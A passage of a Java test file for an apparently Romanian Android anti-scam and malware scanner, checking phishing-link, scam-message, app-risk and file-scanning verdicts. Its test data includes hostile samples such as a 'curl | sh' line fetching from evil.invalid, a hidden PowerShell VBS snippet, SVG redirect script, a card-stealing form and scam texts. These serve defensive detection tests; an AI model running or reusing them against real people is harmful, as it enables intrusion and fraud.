        bad.props.put("ro.boot.verifiedbootstate", "orange"); bad.securityPatch = "2023-03-01"; bad.buildTags = "test-keys";
        bad.suFiles.add("/system/xbin/su"); bad.adbEnabled = true; bad.now = now;
        SystemDefense.Health hb = SystemDefense.health(bad);
        check(hb.score == 0 && hb.minus.size() == 5, "2.7.0: bootloader deblocat + actualizare veche + root + chei de test + USB = scor 0 (" + hb.score + ", " + hb.minus + ")");
        SystemDefense.Device mid = new SystemDefense.Device();
        mid.props.put("ro.boot.verifiedbootstate", "green"); mid.securityPatch = "2026-05-01"; mid.now = now;
        check(SystemDefense.health(mid).score == 85, "2.7.0: actualizare de 7 luni: −15");

        check("auroraex".equals(SystemDefense.investmentWord("AuroraEx", "com.auroraex.app")), "2.7.0: AuroraEx (GhostBroker) = aplicație de investiții");
        check(SystemDefense.investmentWord("Crypto Trade Pro", "com.ctp.app") != null, "2.7.0: „Crypto Trade Pro” = investiții");
        check(SystemDefense.investmentWord("Bursa Profit", "ro.x.y") != null, "2.7.0: cuvinte românești (bursa)");
        check(SystemDefense.investmentWord("Calculator", "com.example.calc") == null && SystemDefense.investmentWord("Assetto Racing", "com.kunos.assetto") == null
            && SystemDefense.investmentWord("Coinbase", "com.coinbase.android") == null && SystemDefense.investmentWord("Kira", "com.kira.mobile") == null,
            "2.7.0: aplicații obișnuite nu sunt luate drept „investiții”");
        check(SystemDefense.disableSteps("X", "com.bad.sys", "Keenadu").contains("pm disable-user --user 0 com.bad.sys"), "2.7.0: pașii conțin comanda de dezactivare corectă");

        Verdict link = la.analyze("http://keepgo123.com/api", false);
        check(link.level == Verdict.Level.MALWARE && hasReason(link, "server de comandă"), "2.7.0: link către serverul backdoor-ului = malware confirmat");
        Verdict gb = la.analyze("https://h5.auroraex.net/invite", false);
        check(gb.level == Verdict.Level.MALWARE, "2.7.0: link către platforma falsă GhostBroker = malware");

        ContentRules rules;
        try (InputStream in = new FileInputStream(new File(assets, "rules/kira_rules.txt"))) { rules = new ContentRules(in); }
        byte[] exploit = ("...commit_creds...prepare_kernel_cred...selinux_enforcing.../proc/kallsyms...").getBytes(StandardCharsets.UTF_8);
        ContentRules.Matcher m = rules.newMatcher(); m.feed(exploit, exploit.length);
        check(hasRule(m, "ROOT_EXPLOIT_KERNEL"), "2.7.0: exploit de root pentru kernel găsit în cod");
        byte[] silent = "sh -c settings put secure enabled_accessibility_services com.x/.S".getBytes(StandardCharsets.UTF_8);
        m = rules.newMatcher(); m.feed(silent, silent.length);
        check(hasRule(m, "SILENT_ACCESSIBILITY"), "2.7.0: activare ascunsă a Accesibilității găsită");
        byte[] normal = "Settings.Secure enabled_accessibility_services getString".getBytes(StandardCharsets.UTF_8);
        m = rules.newMatcher(); m.feed(normal, normal.length);
        check(!hasRule(m, "SILENT_ACCESSIBILITY") && !hasRule(m, "ROOT_EXPLOIT_KERNEL"), "2.7.0: o aplicație care doar citește setarea Accesibilității nu e semnalată");
    }

    // ------------------------------------------------------------------ 2.7.1: APK Auditor report fixes

    static void auditFixes(File root) throws Exception {
        String own = "/data/user/0/com.kira.mobile";
        check(IntentGuard.uriAllowed("content", null, own), "2.7.1: content:// (fișier trimis normal) este acceptat");
        check(IntentGuard.uriAllowed("file", "/storage/emulated/0/Download/a.apk", own), "2.7.1: file:// din Download este acceptat");
        check(!IntentGuard.uriAllowed("file", own + "/databases/kira.db", own, "/data/data/com.kira.mobile"), "2.7.1: file:// către datele private Kira este refuzat");
        check(!IntentGuard.uriAllowed("file", "/data/data/com.kira.mobile/shared_prefs/x.xml", own, "/data/data/com.kira.mobile"), "2.7.1: și pe calea /data/data");
        check(IntentGuard.uriAllowed("file", "/data/data/com.kira.mobileX/a", own, "/data/data/com.kira.mobile"), "2.7.1: alt pachet cu nume asemănător nu e confundat cu Kira");
        check(!IntentGuard.uriAllowed("javascript", "x", own) && !IntentGuard.uriAllowed(null, null, own) && !IntentGuard.uriAllowed("file", null, own),
            "2.7.1: alte scheme / căi lipsă sunt refuzate");
        StringBuilder big = new StringBuilder(); for (int i = 0; i < 6000; i++) big.append("0123456789");
        check(IntentGuard.text(big) == null && IntentGuard.tooLong(big) && IntentGuard.text(null) == null && "salut".equals(IntentGuard.text("salut")),
            "2.7.1: textul primit de la alte aplicații este limitat");
        check("".equals(IntentGuard.usbId("")) && "1A2B-3C4D".equals(IntentGuard.usbId("1A2B-3C4D")) && IntentGuard.usbId("../../x") == null
            && IntentGuard.usbId(null) == null, "2.7.1: id-ul de stick USB este validat");
        check("https://bit.ly/abc".equals(LinkAnalyzer.httpsForRequest("http://bit.ly/abc")) && "https://t.co/x".equals(LinkAnalyzer.httpsForRequest("HTTP://t.co/x"))
            && "https://x.y".equals(LinkAnalyzer.httpsForRequest("https://x.y")), "2.7.1: link scurt http:// este întrebat prin https://");
        String nsc = new String(java.nio.file.Files.readAllBytes(new File(root, "app/src/main/res/xml/network_security_config.xml").toPath()), StandardCharsets.UTF_8);
        String man = new String(java.nio.file.Files.readAllBytes(new File(root, "app/src/main/AndroidManifest.xml").toPath()), StandardCharsets.UTF_8);
        check(nsc.contains("cleartextTrafficPermitted=\"false\"") && man.contains("@xml/network_security_config") && man.contains("usesCleartextTraffic=\"false\""),
            "2.7.1: HTTP necriptat interzis în manifest");
        String db = new String(java.nio.file.Files.readAllBytes(new File(root, "app/src/main/java/com/kira/mobile/KiraDatabase.java").toPath()), StandardCharsets.UTF_8);
        check(!java.util.regex.Pattern.compile("rawQuery\\(\"[^\"]*\"\\s*\\+").matcher(db).find() && !db.contains("FROM \" +"),
            "2.7.1: nicio interogare SQL lipită din bucăți de text");
    }

    // ------------------------------------------------------------------ 2.9.0: what the scan trial of 2.8.0 missed or accused wrongly

    static void links290() {
        for (String ok : new String[]{"https://mail.yahoo.com/", "https://mail.ru/", "https://finance.yahoo.com/quote/AAPL", "https://www.google.co.id/", "https://www.google.com.tw/search?q=a",
            "https://www.amazon.ca/dp/B0", "https://astro.build/", "https://www.digi.ro/", "https://www.vinted.ro/", "https://www.erovinieta.ro/"})
            notThreat(ok, "2.9.0: site adevărat, nu imitație: " + ok);
        for (String bad : new String[]{"https://mybcr-george.com/", "https://digi-factura.top/plata", "https://dpd-livrare.info/taxa", "https://vinted-plata.shop/", "https://erovinieta-amenda.com/plata",
            "https://bt-verificare.pages.dev/login", "https://ledger-recovery.com/seed"})
            threat(bad, "2.9.0: imitație prinsă: " + bad);
        check(!la.analyze("https://my-blog.pages.dev/", false).isThreat(), "2.9.0: pagină obișnuită pe pages.dev: doar Atenție");
        check("fancourier".equals(LinkAnalyzer.brandNamed("FAN Courier - plata")) && LinkAnalyzer.brandNamed("Rețete de iarnă") == null, "2.9.0: marca din titlul unei pagini");
        check(LinkAnalyzer.belongsTo("secure.bcr.ro", "bcr") && !LinkAnalyzer.belongsTo("bcr.ro.evil.top", "bcr"), "2.9.0: adresa aparține sau nu mărcii");
        check(LinkAnalyzer.extractUrls("Am pus Kira-2.9.0.apk și tabel.xlsx pe card").isEmpty(), "2.9.0: un nume de fișier nu este un link");
    }

    static Verdict message(String t) { return la.analyzeMessage(t, LinkAnalyzer.extractUrls(t).size()); }

    static void messages290() {
        String[] bad = {
            "Comanda ta de Craciun a fost retinuta. Achita taxa de 4,99 lei: https://comanda-craciun.top/plata",
            "Comanda ta de Crăciun a fost reținută. Achită 4,99 lei: https://comanda-craciun.top",
            "Mama, mi-am scapat telefonul in apa, asta e numarul meu temporar. Poti sa achiti tu pentru mine o factura de 1.850 lei?",
            "Oferim 300 euro pe luna daca ne lasi sa folosim contul tau bancar pentru incasari.",
            "Buna, aici directorul Popescu. Sunt intr-o sedinta, nu pot vorbi. Fa un transfer de 23.500 lei, iti trimit IBAN-ul.",
            "Ti-am spart telefonul si am filmarea cu tine. Ai 48 de ore sa trimiti 1000 euro in Bitcoin.",
            "Un remediu simplu vindeca diabetul in 7 zile. Comanda azi cu 90% reducere.",
            "yo bro i accidentally reported your steam account, contact steam admin on discord to not get banned",
            "Apartamentul e disponibil, dar eu sunt in Anglia. Trimiteti garantia de 400 euro si va trimit cheile prin curier.",
            "Oferim gratuit catelusi Husky. Platiti doar transportul 250 lei in avans.",
            "Credit aprobat 50.000 lei fara verificare. Achitati doar 300 lei comision de analiza.",
            "Te-am adaugat in grupul nostru VIP de semnale. Depune minim 500 USDT ca sa incepi.",
            "Va invitam cu drag la nunta noastra! Descarcati invitatia: Invitatie_Nunta.apk",
            "Va ajutam sa va recuperati banii pierduti. Instalati AnyDesk si dictati-ne numarul care apare."};
        for (String t : bad) check(message(t).isThreat(), "2.9.0 înșelătorie prinsă: " + t);
        String[] attention = {
            "Ti-am trimis din greseala 700 lei pe Revolut, te rog trimite-i inapoi pe acest cont",
            "Va informam ca ne-am schimbat contul bancar. Va rugam sa achitati factura 1182 in noul IBAN: RO12BREL0002003456789000.",
            "Revolut: O plata de 1.249,00 EUR catre Binance este in asteptare. Daca nu o recunosti suna la 0312294410",
            "Hi, is this Jessica from the golf club? Oh sorry, wrong number! You seem kind, where are you from?",
            "Vand 2 bilete Untold la jumatate de pret, trimit prin email dupa ce faceti plata pe Revolut."};
        for (String t : attention) check(message(t).level != Verdict.Level.CLEAN, "2.9.0 mesaj cu semn de întrebare: cel puțin Atenție: " + t);
        String[] good = {
            "Atentie la fraude! BRD nu va suna niciodata pentru a va cere sa mutati banii intr-un cont sigur. Inchideti si sunati la 021 302 6161.",
            "Bitcoin a crescut cu 4% in ultimele 24 de ore si a ajuns la 98.000 de dolari, potrivit CoinGecko.",
            "Mi-am spart telefonul, vin sa il repar maine la service, ajung dupa 5.",
            "Comanda ta nr. 77812 a fost predata curierului si ajunge maine intre 10 si 14. Plata la livrare: 129,99 lei.",
            "Ti-am trimis 200 lei pe Revolut pentru cina de aseara. Multumesc!",
            "Sunt directorul scolii, va astept la sedinta cu parintii joi la 18:00.",
            "Am filmarea de la nunta, ti-o trimit pe stick duminica cand ne vedem.",
            "Tratamentul pentru diabet se elibereaza lunar de la farmacie, cu reteta de la medicul de familie, valabila 30 de zile.",
            "Dam spre adoptie 3 catelusi, se pot vedea in Cluj, in cartierul Marasti. Fara nicio taxa."};
        for (String t : good) check(message(t).level == Verdict.Level.CLEAN, "2.9.0 mesaj normal, curat: " + t);
        check(!message("Salut tuturor, mi-am schimbat numarul, acesta e noul meu numar. Va pup, Andreea").isThreat(), "2.9.0: anunțul unui număr nou nu e înșelătorie");
        check(!message("[GitHub] A new SSH key was added to your account. If you believe this key was added in error, remove it at https://github.com/settings/keys").isThreat(), "2.9.0: e-mailul GitHub despre o cheie nouă nu e înșelătorie");
    }

    static SideloadRisk.Facts facts(String label) { SideloadRisk.Facts f = new SideloadRisk.Facts(); f.label = label; f.internet = true; return f; }
    static boolean suspicious(SideloadRisk.Facts f) { for (SideloadRisk.Finding x : SideloadRisk.judge(f)) if (x.suspicious) return true; return false; }

    static void apps290(File assets) throws Exception {
        SideloadRisk.Facts f = facts("Poșta Română Colet"); f.smsRead = true;
        check(suspicious(f), "2.9.0: aplicație „de curierat” care citește SMS: Suspect");
        f.genuine = true;
        check(SideloadRisk.judge(f).isEmpty(), "2.9.0: aceeași aplicație, semnată de firma adevărată: nimic");
        f = facts("Family Sync"); f.smsRead = f.calls = f.location = f.hidden = true;
        check(suspicious(f), "2.9.0: aplicație ascunsă care citește SMS, apeluri și locația: Suspect");
        f = facts("Backup SMS"); f.smsRead = true;
        check(!suspicious(f) && !SideloadRisk.judge(f).isEmpty(), "2.9.0: backup de SMS: doar Atenție");
        f = facts("Mesaje"); f.smsRead = f.smsSend = f.smsApp = true;
        check(SideloadRisk.judge(f).isEmpty(), "2.9.0: aplicația de SMS a telefonului: nimic");
        f = facts("Protecție Card"); f.cardEmulation = true;
        check(suspicious(f), "2.9.0: „Protecție Card” care se poartă ca un card NFC: Suspect");
        f = facts("Suport Bancar"); f.redirectCalls = true;
        check(suspicious(f), "2.9.0: aplicație „de bancă” care poate redirecționa apelurile: Suspect");
        check(SideloadRisk.costume("Calculator") == null && SideloadRisk.costume("Ingrediente") == null, "2.9.0: nume obișnuite nu sunt un costum");

        KnownApps ka;
        try (InputStream in = new FileInputStream(new File(assets, "lists/known_apps.txt"))) { ka = new KnownApps(in); }
        java.util.List<String> mine = java.util.Collections.singletonList("00");
        for (String n : new String[]{"BT Pay Reactivare", "BCR Plata Colet", "Revolut Card Validare"})
            check(ka.check("com.a.b", n, mine).impostor(), "2.9.0: nume imitat cu un cuvânt în plus: " + n);
        KnownApps.Result curs = ka.check("com.curs.valutar", "Curs BCR Euro", mine);
        check(curs.kind == KnownApps.Kind.MENTIONS, "2.9.0: „Curs BCR Euro” doar menționează banca: Atenție, nu Suspect");
        for (String n : new String[]{"Ingrediente", "Revolta Istoriei", "Calculator simplu"})
            check(ka.check("com.a.b", n, mine).kind == KnownApps.Kind.NONE, "2.9.0: nume care doar seamănă: nimic (" + n + ")");
    }

    static byte[] tar(String name, byte[] data) {
        byte[] out = new byte[512 + (data.length + 511) / 512 * 512 + 1024];
        byte[] n = name.getBytes(StandardCharsets.UTF_8);
        System.arraycopy(n, 0, out, 0, n.length);
        byte[] size = String.format("%011o", data.length).getBytes(StandardCharsets.US_ASCII);
        System.arraycopy(size, 0, out, 124, size.length);
        out[156] = '0';
        System.arraycopy("ustar".getBytes(StandardCharsets.US_ASCII), 0, out, 257, 5);
        System.arraycopy(data, 0, out, 512, data.length);
        return out;
    }

    static byte[] gz(byte[] data) throws Exception {
        java.io.ByteArrayOutputStream b = new java.io.ByteArrayOutputStream();
        try (java.util.zip.GZIPOutputStream z = new java.util.zip.GZIPOutputStream(b)) { z.write(data); }
        return b.toByteArray();
    }

    static Verdict file(ContentAnalyzer a, File assets, String name, String text) throws Exception { return scanBytes(a, assets, name, text.getBytes(StandardCharsets.UTF_8)); }

    static void files290(File assets) throws Exception {
        ContentAnalyzer a = analyzer(assets);
        byte[] eicar = ContentAnalyzer.EICAR.getBytes(StandardCharsets.US_ASCII);
        check(scanBytes(a, assets, "x.tar", tar("eicar.com", eicar)).level == Verdict.Level.MALWARE, "2.9.0: TAR deschis");
        check(scanBytes(a, assets, "x.gz", gz(eicar)).level == Verdict.Level.MALWARE, "2.9.0: GZIP deschis");
        check(scanBytes(a, assets, "x.tar.gz", gz(tar("a/eicar.com", eicar))).level == Verdict.Level.MALWARE, "2.9.0: TAR.GZ deschis");
        Verdict plain = scanBytes(a, assets, "ok.tar.gz", gz(tar("a/note.txt", "salut".getBytes(StandardCharsets.UTF_8))));
        check(plain.level == Verdict.Level.CLEAN && plain.status == Verdict.Status.FULL, "2.9.0: TAR.GZ curat este Curat, nu parțial");
        byte[] cut = gz(tar("a/note.txt", new byte[5000]));
        check(scanBytes(a, assets, "rupt.tar.gz", java.util.Arrays.copyOf(cut, cut.length - 30)).status != Verdict.Status.FULL, "2.9.0: TAR.GZ rupt nu este declarat verificat complet");

        String phish = "https://bancatransilvania-login.com/verify";
        check(file(a, assets, "oferta.url", "[InternetShortcut]\r\nURL=" + phish + "\r\n").isThreat(), "2.9.0: link fals în .url");
        check(file(a, assets, "inv.ics", "BEGIN:VCALENDAR\r\nDESCRIPTION:https://bancatransilvania-\r\n login.com/verify\r\nEND:VCALENDAR").isThreat(), "2.9.0: link fals în invitație (rând rupt)");
        String b64 = java.util.Base64.getEncoder().encodeToString(("Confirmati: " + phish).getBytes(StandardCharsets.UTF_8));
        check(file(a, assets, "m.eml", "Subject: a\r\nContent-Transfer-Encoding: base64\r\n\r\n" + b64 + "\r\n").isThreat(), "2.9.0: link fals în e-mail base64");
        check(file(a, assets, "f.pdf", "%PDF-1.5\n1 0 obj<</S/URI/URI(" + phish + ")>>endobj\n").isThreat(), "2.9.0: link fals în PDF");
        java.util.zip.Deflater d = new java.util.zip.Deflater(); d.setInput(("<</S/URI/URI(" + phish + ")>>").getBytes(StandardCharsets.US_ASCII)); d.finish();
        byte[] packed = new byte[500]; int pn = d.deflate(packed);
        java.io.ByteArrayOutputStream pdf = new java.io.ByteArrayOutputStream();
        pdf.write("%PDF-1.5\n1 0 obj<</Type/ObjStm/Filter/FlateDecode>>stream\n".getBytes(StandardCharsets.US_ASCII)); pdf.write(packed, 0, pn); pdf.write("\nendstream endobj".getBytes(StandardCharsets.US_ASCII));
        check(scanBytes(a, assets, "f2.pdf", pdf.toByteArray()).isThreat(), "2.9.0: link fals în partea comprimată a unui PDF");
        check(!file(a, assets, "ok.pdf", "%PDF-1.5\n1 0 obj<</S/URI/URI(https://www.bcr.ro/)>>endobj\n").isThreat(), "2.9.0: PDF cu link adevărat: nesemnalat");

        String rel = "<Relationships><Relationship Type=\"http://schemas/attachedTemplate\" Target=\"http://evil.invalid/t.dotm\" TargetMode=\"External\"/></Relationships>";
        check(scanBytes(a, assets, "o.docx", zip("word/document.xml", "<w/>", "word/_rels/settings.xml.rels", rel)).isThreat(), "2.9.0: docx care aduce un șablon de pe internet");
        check(!scanBytes(a, assets, "o.docx", zip("word/document.xml", "<w/>", "word/_rels/document.xml.rels", "<Relationships><Relationship Type=\"http://schemas/hyperlink\" Target=\"https://www.bcr.ro/\" TargetMode=\"External\"/></Relationships>")).isThreat(), "2.9.0: docx cu link adevărat: nesemnalat");

        String form = "Numărul cardului<input name=cc>Cod CVC<input name=cvc></form>";
        check(file(a, assets, "fan.html", "<title>FAN Courier plata</title><form action='https://evil.invalid/p'>" + form).isThreat(), "2.9.0: pagină falsă de curier, fără câmp de parolă");
        check(!file(a, assets, "magazin.html", "<title>Plata comanda</title><form action='https://secure.netopia-payments.com/x'>" + form + "<form>Login<input type=\"password\"></form>").isThreat(), "2.9.0: magazin cu plată prin Netopia: nu e Suspect");
        check(!file(a, assets, "articol.html", "<title>Cum alegi un card</title><p>Nu da nimănui codul CVV sau numărul de card.</p>").isThreat(), "2.9.0: articol despre carduri: nesemnalat");
        check(file(a, assets, "d.html", "<script>var x=new Blob([atob('SU5F')]);l.download=\"Factura.iso\";</script>").isThreat(), "2.9.0: pagină care fabrică un fișier");
        check(file(a, assets, "p.svg", "<svg><script>location='https://evil.invalid/'</script></svg>").isThreat() && !file(a, assets, "p.svg", "<svg><path d='M0 0'/></svg>").isThreat(), "2.9.0: SVG cu script");
        check(file(a, assets, "u.sh", "#!/bin/sh\ncurl -s http://evil.invalid/x | sh\n").isThreat() && !file(a, assets, "u.sh", "#!/bin/sh\ncurl -O https://nodejs.org/a.tgz\n").isThreat(), "2.9.0: script curl | sh");
        check(file(a, assets, "f.vbs", "Set o=CreateObject(\"WScript.Shell\")\no.Run \"powershell -w hidden\"").isThreat(), "2.9.0: script Windows ascuns");
        check(!file(a, assets, "lib.js", "var x=window.XMLHttpRequest?new XMLHttpRequest():new ActiveXObject('Microsoft.XMLHTTP');").isThreat(), "2.9.0: bibliotecă JavaScript obișnuită: nesemnalată");
        check(FileClues.name("factura\u202egpj.exe").level == Verdict.Level.SUSPICIOUS && FileClues.name("factură 2026.pdf") == null, "2.9.0: nume întors cu semn invizibil");
        YaraLite y = new YaraLite("rule Bad { strings: $a = \"\\xZZ\" condition: $a }\nrule Good { strings: $a = \"ok\" condition: $a }");
        check(y.size() == 1 && y.errors.size() == 1, "2.9.0: o regulă YARA cu \\x greșit nu le oprește pe celelalte");
    }

    // ------------------------------------------------------------------ 3.0.0

    static AppRules.Hit hit(String id, String severity) { return new AppRules.Hit(id, severity, "text", "„cuvânt” în classes.dex", false); }
    static boolean threat(AppRules.Result r) { for (AppRules.Line l : r.lines) if (l.level == Verdict.Level.SUSPICIOUS || l.level == Verdict.Level.MALWARE) return true; return false; }

    static Set<String> ruleIds(File assets, String text) throws Exception {
        ContentRules rules;
        try (InputStream in = new FileInputStream(new File(assets, "rules/kira_rules.txt"))) { rules = new ContentRules(in); }
        ContentRules.Matcher m = rules.newMatcher();
        byte[] b = text.getBytes(StandardCharsets.ISO_8859_1); m.feed(b, b.length);
        Set<String> out = new java.util.HashSet<String>();
        for (ContentRules.Rule r : m.matches()) out.add(r.id);
        return out;
    }

    static void rules300(File assets) throws Exception {
        // the Xiaomi Gallery case: one miner word, no code, put there by the maker of the phone
        Set<String> one = ruleIds(assets, "zgomot xmrig zgomot"), two = ruleIds(assets, "xmrig --donate-level 1 stratum+tcp://pool.invalid:3333");
        check(!one.contains("MINER_XMRIG") && one.contains("MINER_WORD"), "3.0.0: un singur cuvânt de miner nu e regula de miner " + one);
        check(two.contains("MINER_XMRIG"), "3.0.0: două semne de miner: regula se aprinde " + two);
        AppRules.Facts maker = new AppRules.Facts(); maker.preinstalled = true;
        AppRules.Result g = AppRules.judge(java.util.Arrays.asList(hit("MINER_WORD", "hint")), maker);
        check(g.lines.isEmpty(), "3.0.0: Galeria preinstalată cu un cuvânt întâmplător: nicio alarmă");
        AppRules.Facts f = new AppRules.Facts();
        check(!threat(AppRules.judge(java.util.Arrays.asList(hit("MINER_WORD", "hint")), f)), "3.0.0: aplicație obișnuită cu un cuvânt de miner: nicio alarmă");
        f.minerFile = true;
        AppRules.Result mf = AppRules.judge(java.util.Arrays.asList(hit("MINER_WORD", "hint")), f);
        check(threat(mf) && mf.lines.get(0).text.contains("cuvânt"), "3.0.0: cuvânt + fișier de miner: Suspect, cu locul în care a fost găsit");
        AppRules.Facts h = new AppRules.Facts(); h.hidden = true;
        check(AppRules.judge(java.util.Arrays.asList(hit("MINER_XMRIG", "malware")), h).lines.get(0).level == Verdict.Level.MALWARE, "3.0.0: miner ascuns fără iconiță: tot malware");
        check(threat(AppRules.judge(java.util.Arrays.asList(hit("MINER_STRATUM", "suspicious")), new AppRules.Facts())), "3.0.0: miner nedeclarat: tot Suspect");
        AppRules.Facts d = new AppRules.Facts(); d.declaredMiner = true;
        check(!threat(AppRules.judge(java.util.Arrays.asList(hit("MINER_STRATUM", "suspicious")), d)), "3.0.0: miner care spune că e miner: doar informare");

        // Telegram bot: alone it can be the owner's alert app, with messages or notifications it is a thief
        AppRules.Facts t = new AppRules.Facts();
        check(!threat(AppRules.judge(java.util.Arrays.asList(hit("TELEGRAM_C2", "suspicious")), t)), "3.0.0: bot Telegram fără acces la date: doar informare");
        t.notifications = true;
        check(threat(AppRules.judge(java.util.Arrays.asList(hit("TELEGRAM_C2", "suspicious")), t)), "3.0.0: bot Telegram + notificări: Suspect");
        AppRules.Facts r = new AppRules.Facts();
        check(!threat(AppRules.judge(java.util.Arrays.asList(hit("SILENT_ACCESSIBILITY", "suspicious")), r)), "3.0.0: o comandă din ajutorul unei aplicații: doar informare");
        r.hiddenCode = true;
        check(threat(AppRules.judge(java.util.Arrays.asList(hit("SILENT_ACCESSIBILITY", "suspicious")), r)), "3.0.0: aceeași comandă + cod ascuns: Suspect");
        check(threat(AppRules.judge(java.util.Arrays.asList(hit("ROOT_EXPLOIT_KERNEL", "suspicious")), maker)), "3.0.0: exploit de root și într-o aplicație preinstalată: Suspect");

        check(ruleIds(assets, "tonutils-proxy abc.adnl").contains("TUNNEL_TON") && !ruleIds(assets, "tonutils").contains("TUNNEL_TON"), "3.0.0: proxy TON: numai cu două semne");
        check(!ruleIds(assets, "socks5 ssh-rsa").contains("TUNNEL_SOCKS") && ruleIds(assets, "Lcom/jcraft/jsch/Session; setPortForwardingR ssh-rsa").contains("TUNNEL_SOCKS"), "3.0.0: tunel SSH: numai cu două semne");

        // RemControl, TrickMo C
        SideloadRisk.Facts s = facts("Filme HD"); s.vpn = true;
        check(!suspicious(s), "3.0.0: VPN singur: nu e suspect");
        s.accessibility = true;
        check(suspicious(s), "3.0.0: VPN propriu + Accesibilitate, din afara magazinului: Suspect");
        s.genuine = true; check(!suspicious(s), "3.0.0: aceeași, semnată de firma adevărată: nimic");
        SideloadRisk.Facts ad = facts("AdGuard"); ad.vpn = true; ad.accessibility = true; ad.type = "security";
        check(!suspicious(ad) && !SideloadRisk.judge(ad).isEmpty(), "3.0.0: blocator de reclame cu VPN + Accesibilitate: doar Atenție");
        ad.label = "Super VPN Antivirus";
        check(suspicious(ad), "3.0.0: „Super VPN Antivirus” cu VPN + Accesibilitate: Suspect, numele singur nu îl scuză");
        SideloadRisk.Facts tn = facts("Terminal SSH"); tn.tunnel = true;
        check(SideloadRisk.judge(tn).isEmpty(), "3.0.0: tunel fără Accesibilitate: nimic");
        tn.accessibility = true; check(suspicious(tn), "3.0.0: tunel + Accesibilitate: Suspect");
        String ioc = new String(java.nio.file.Files.readAllBytes(new File(assets, "lists/backdoor_iocs.txt").toPath()), StandardCharsets.UTF_8);
        check(ioc.contains("domain|bnbnhura.top|") && ioc.contains("domain|tvtap-hd.app|"), "3.0.0: domeniile RemControl sunt în listă");

        PackerDetector.Result dz = new PackerDetector.Result(); dz.disguised = "assets/logo.png";
        check(PackerDetector.lines(dz, false, true).get(0).suspicious, "3.0.0: cod deghizat + ferestre peste alte aplicații: Suspect");
        check(PackerDetector.lines(dz, true).get(0).suspicious && !PackerDetector.lines(dz, false).get(0).suspicious, "3.0.0: cod deghizat: Suspect doar împreună cu acces sensibil");
    }

    static void permissions300(File assets) throws Exception {
        PermissionAudit pa;
        try (InputStream t = new FileInputStream(new File(assets, "rules/app_types.txt")); InputStream m = new FileInputStream(new File(assets, "ml/kira_perm.txt"))) { pa = new PermissionAudit(t, m); }
        String P = "android.permission.";
        check(PermissionAudit.access(PermissionAudit.perm(P + "CAMERA")) == PermissionAudit.USUAL && PermissionAudit.access(PermissionAudit.perm(P + "MANAGE_EXTERNAL_STORAGE")) == PermissionAudit.SPECIAL
            && PermissionAudit.access(PermissionAudit.perm(P + "QUERY_ALL_PACKAGES")) == PermissionAudit.LISTED, "3.0.0: permisiuni obișnuite, acces special și doar listate");
        PermissionAudit.Input in = app("com.miui.gallery", "Galerie", "INTERNET", "READ_MEDIA_IMAGES", "READ_EXTERNAL_STORAGE", "RECORD_AUDIO", "ACCESS_LOCAL_NETWORK", "POST_NOTIFICATIONS");
        in.granted.add(P + "READ_MEDIA_VISUAL_USER_SELECTED");
        PermissionAudit.Report r = pa.audit(in);
        java.util.Map<String, PermissionAudit.Row> rows = new java.util.HashMap<String, PermissionAudit.Row>();
        for (PermissionAudit.Row x : r.rows) rows.put(x.perm.key.replace(P, ""), x);
        check(!rows.containsKey("READ_EXTERNAL_STORAGE") && rows.get("READ_MEDIA_IMAGES").state.equals("doar cele alese de tine"), "3.0.0: „Fișiere și poze: nepermisă” nu mai apare lângă „Poze”");
        check(rows.containsKey("ACCESS_LOCAL_NETWORK") && rows.containsKey("POST_NOTIFICATIONS"), "3.0.0: Notificări și Dispozitive din apropiere au nume clare");
        in.sdk = 30; boolean old = false;
        for (PermissionAudit.Row x : pa.audit(in).rows) old |= x.perm.key.endsWith("READ_EXTERNAL_STORAGE");
        check(old, "3.0.0: pe Android 11 permisiunea veche rămâne arătată");
        in.sdk = 34; in.unknown.add(P + "ACCESS_LOCAL_NETWORK"); boolean unk = false;
        for (PermissionAudit.Row x : pa.audit(in).rows) unk |= x.perm.key.endsWith("ACCESS_LOCAL_NETWORK");
        check(!unk, "3.0.0: o permisiune pe care telefonul nu o cunoaște nu apare ca refuzată");
        PermissionAudit.Report sms = pa.audit(app("ro.demo.calc", "Calculator", "READ_SMS"));
        check(sms.unusual.size() == 1 && sms.unusual.get(0).explanation().contains("La ce i-ar folosi, probabil") && sms.unusual.get(0).explanation().contains("presupunere"), "3.0.0: permisiune neobișnuită: explicată ca presupunere");
        for (PermissionAudit.Perm p : PermissionAudit.CATALOG) if (PermissionAudit.likelyUse(p) == null || PermissionAudit.likelyUse(p).isEmpty() || PermissionAudit.place(p).isEmpty()) check(false, "3.0.0: fără explicație: " + p.key);
        TrackerDetector.Result none = new TrackerDetector.Result();
        List<PermissionAudit.Line> l = PermissionAudit.privacyLines(null, none);
        check(l.size() == 1 && l.get(0).text.startsWith("Nu am putut citi codul"), "3.0.0: fără cod citit nu spune „Nu am găsit urmăritori”");
    }

    static void pdf300(File assets) throws Exception {
        YaraLite base;
        try (InputStream in = new FileInputStream(new File(assets, "rules/yara/kira_base.yar"))) { base = new YaraLite(in); }
        String[] bad = { "/OpenAction<</S/JavaScript/JS(x)>>", "/OpenAction<</S/J#61vaScript/JS(x)>>", "/AA\n<</O<</S/JavaScript/JS 5 0 R>>>>", "/AA\r\n<</O<</S/J#61vaScript/JS <78>>>>>" };
        for (String b : bad) check(yaraHits(base, ("%PDF-1.5\n1 0 obj<<" + b + ">>").getBytes(StandardCharsets.ISO_8859_1)).contains("Kira_PDF_JavaScript"), "3.0.0: PDF cu JavaScript pornit singur: " + b.replaceAll("\\s", "·"));
        check(!yaraHits(base, "%PDF-1.5\n1 0 obj<</OpenAction 3 0 R>> a/JSb /AAz".getBytes(StandardCharsets.ISO_8859_1)).contains("Kira_PDF_JavaScript"), "3.0.0: PDF obișnuit cu litere întâmplătoare: nesemnalat");
    }

    static byte[] drain(InputStream in) throws Exception { java.io.ByteArrayOutputStream o = new java.io.ByteArrayOutputStream(); byte[] b = new byte[999]; for (int n; (n = in.read(b)) > 0; ) o.write(b, 0, n); return o.toByteArray(); }

    static void safety300(File assets) throws Exception {
        byte[] data = new byte[200_000]; new java.util.Random(3).nextBytes(data);
        File t = File.createTempFile("kira-carantina", ".bin"); t.deleteOnExit();
        SafeCopy.Done d = SafeCopy.store(new ByteArrayInputStream(data), t, (byte) 0x5a, 1 << 20, Hashing.sha256(data));
        check(d.size == data.length && !java.util.Arrays.equals(java.nio.file.Files.readAllBytes(t.toPath()), data), "3.0.0: carantina scrie o copie mascată");
        java.io.ByteArrayOutputStream back = new java.io.ByteArrayOutputStream();
        check(SafeCopy.unmask(t, (byte) 0x5a, back).sha256.equals(d.sha256) && java.util.Arrays.equals(back.toByteArray(), data), "3.0.0: restaurarea dă înapoi exact același fișier");
        boolean changed = false, big = false;
